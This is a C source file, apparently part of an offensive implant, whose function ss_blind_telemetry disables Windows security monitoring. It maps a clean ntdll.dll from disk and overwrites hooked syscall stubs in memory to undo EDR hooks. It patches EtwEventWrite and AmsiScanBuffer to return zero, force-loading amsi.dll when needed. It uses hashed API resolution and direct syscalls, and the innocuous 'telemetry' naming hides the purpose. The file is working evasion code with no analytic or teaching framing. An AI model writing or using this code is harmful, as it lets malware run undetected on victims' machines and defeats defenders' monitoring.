
#include "telemetry.h"

#ifdef telemetry

#include "stomp.h"
#include "apt/preflight.h"

#ifndef NT_SUCCESS
#define NT_SUCCESS(s) (((LONG)(s)) >= 0)
#endif

extern const unsigned int g_h_etweventwrite;
extern const unsigned int g_h_amsiscanbuffer;
extern const unsigned int g_h_ntallocatevirtualmemory;
extern const unsigned int g_h_ntprotectvirtualmemory;
extern const unsigned int g_h_ntcreatethreadex;
extern const unsigned int g_h_ntfreevirtualmemory;
extern const unsigned int g_h_ntcreatefile;
extern const unsigned int g_h_ntreadfile;
extern const unsigned int g_h_ntcreatesection;
extern const unsigned int g_h_ntmapviewofsection;

#ifdef dbg_on
static void tl_dbg_cnt(const char* tag, unsigned int n) {
    static const char hx[] = "0123456789abcdef";
    char buf[64];
    int i = 0;
    int j;
    while (*tag && i < 40)
        buf[i++] = *tag++;
    buf[i++] = '0';
    buf[i++] = 'x';
    for (j = 28; j >= 0; j -= 4)
        buf[i++] = hx[(n >> j) & 0xF];
    buf[i] = 0;
    ss_dbg(buf);
}
#define TLDBG(m) ss_dbg(m)
#define TLDBGC(t, n) tl_dbg_cnt(t, (unsigned int)(n))
#else
#define TLDBG(m) ((void)0)
#define TLDBGC(t, n) ((void)0)
#endif

static int tl_protect(void* addr, size_t size, unsigned long newprot, unsigned long* old) {
    void* base = addr;
    unsigned long long sz = (unsigned long long)size;
    unsigned long prev = 0;
    if (!ssn_NtProtectVirtualMemory)
        return 0;
    if (old)
        *old = 0;
    return NT_SUCCESS(sl_NtProtectVirtualMemory((HANDLE)-1, &base, &sz, newprot,
                                                old ? old : &prev))
               ? 1
               : 0;
}

static int tl_patch_ret(void* fn) {
    unsigned char* b = (unsigned char*)fn;
    unsigned long old = 0;
    size_t avail;
    if (!b)
        return 0;
    avail = 0x1000u - ((uintptr_t)b & 0xFFFu);
    if (avail < 6)
        return 0;
    if (!tl_protect(b, 8, PAGE_READWRITE, &old)) {
        TLDBG("patch_rwf");
        return 0;
    }
    b[0] = 0xB8;
    b[1] = 0x00;
    b[2] = 0x00;
    b[3] = 0x00;
    b[4] = 0x00;
    b[5] = 0xC3;
    if (!tl_protect(b, 8, old ? old : PAGE_EXECUTE_READ, 0))
        TLDBG("patch_rxf");
    return 1;
}

static unsigned int tl_le32(const unsigned char* p) {
    return (unsigned int)p[0] | ((unsigned int)p[1] << 8) |
           ((unsigned int)p[2] << 16) | ((unsigned int)p[3] << 24);
}

static int tl_unhook_one(ctx_t* ctx, unsigned int fhash, unsigned int live_ssn,
                         const unsigned char* clean, unsigned long long clean_size) {
    unsigned char* live = (unsigned char*)ss_export_by_hash(ctx, ctx->ntdll, fhash);
    unsigned long long rva;
    const unsigned char* cstub;
    unsigned long old = 0;
    int n;
    if (!live || !clean || (uintptr_t)live < (uintptr_t)ctx->ntdll)
        return 0;
    rva = (unsigned long long)((uintptr_t)live - (uintptr_t)ctx->ntdll);

    if (!rva || rva + 32 > clean_size)
        return 0;
    cstub = clean + rva;
    n = ss_stub_len((void*)cstub);
    if (!n)
        return 0;
    if (ss_stub_len(live))
        return 0;
    if (!live_ssn || tl_le32(cstub + 4) != live_ssn)
        return 0;

    if ((unsigned long long)n > 0x1000u - ((uintptr_t)live & 0xFFFu))
        return 0;
    if (!tl_protect(live, (size_t)n, PAGE_READWRITE, &old))
        return 0;
    {
        int i;
        for (i = 0; i < n; i++)
            live[i] = cstub[i];
    }
    if (!tl_protect(live, (size_t)n, old ? old : PAGE_EXECUTE_READ, 0))
        TLDBG("unhook_rxf");
    return 1;
}

void ss_blind_telemetry(ctx_t* ctx) {
    void* fn;
    int restored = 0;
    void* clean = 0;

    if (!ctx || !ctx->ntdll)
        return;

    if (ssn_NtCreateFile && ssn_NtReadFile && ssn_NtCreateSection &&
        ssn_NtMapViewOfSection && ssn_NtProtectVirtualMemory &&
        ssn_NtAllocateVirtualMemory && ssn_NtCreateThreadEx &&
        ssn_NtFreeVirtualMemory) {
        static const WCHAR tl_ntdll[] = L"ntdll.dll";
        WCHAR dir[260];
        WCHAR full[320];
        unsigned long long csize = 0;
        if (ss_system32(ctx, dir, (int)(sizeof(dir) / sizeof(dir[0])))) {
            unsigned int n = 0;
            int i = 0;
            full[n++] = L'\\';
            full[n++] = L'?';
            full[n++] = L'?';
            full[n++] = L'\\';
            while (dir[i] && n < 300)
                full[n++] = dir[i++];
            i = 0;
            while (tl_ntdll[i] && n < 318)
                full[n++] = tl_ntdll[i++];
            full[n] = 0;
            if (ss_map_image_backed(ctx, full, tl_ntdll, 0, &clean, &csize) && clean) {
                unsigned int hs[8];
                unsigned int sn[8];
                int k;
                hs[0] = g_h_ntallocatevirtualmemory;
                hs[1] = g_h_ntprotectvirtualmemory;
                hs[2] = g_h_ntcreatethreadex;
                hs[3] = g_h_ntfreevirtualmemory;
                hs[4] = g_h_ntcreatefile;
                hs[5] = g_h_ntreadfile;
                hs[6] = g_h_ntcreatesection;
                hs[7] = g_h_ntmapviewofsection;
                sn[0] = ssn_NtAllocateVirtualMemory;
                sn[1] = ssn_NtProtectVirtualMemory;
                sn[2] = ssn_NtCreateThreadEx;
                sn[3] = ssn_NtFreeVirtualMemory;
                sn[4] = ssn_NtCreateFile;
                sn[5] = ssn_NtReadFile;
                sn[6] = ssn_NtCreateSection;
                sn[7] = ssn_NtMapViewOfSection;
                for (k = 0; k < 8; k++)
                    if (tl_unhook_one(ctx, hs[k], sn[k], (const unsigned char*)clean, csize))
                        restored++;
            }
        }
    }
    TLDBGC("unhook_", restored);
    (void)restored;

    fn = ss_export_by_hash(ctx, ctx->ntdll, g_h_etweventwrite);
    if (fn && tl_patch_ret(fn))
        TLDBG("etw_patched");
    else
        TLDBG("etw_skip");

    {
        HMODULE amsi = ctx->GetModuleHandleA ? ctx->GetModuleHandleA("amsi.dll") : 0;
        if (!amsi && ctx->LoadLibraryA) {
            amsi = ctx->LoadLibraryA("amsi.dll");
            if (amsi)
                TLDBG("amsi_forced");
        }
        if (amsi) {
            fn = ss_export_by_hash(ctx, (PVOID)amsi, g_h_amsiscanbuffer);
            if (fn && tl_patch_ret(fn))
                TLDBG("amsi_patched");
            else
                TLDBG("amsi_skip");
        } else {
            TLDBG("amsi_skip");
        }
    }

    if (clean && ssn_NtUnmapViewOfSection) {
        sl_NtUnmapViewOfSection((HANDLE)-1, clean);
        TLDBG("ntdll_unmapped");
    }
}

#endif
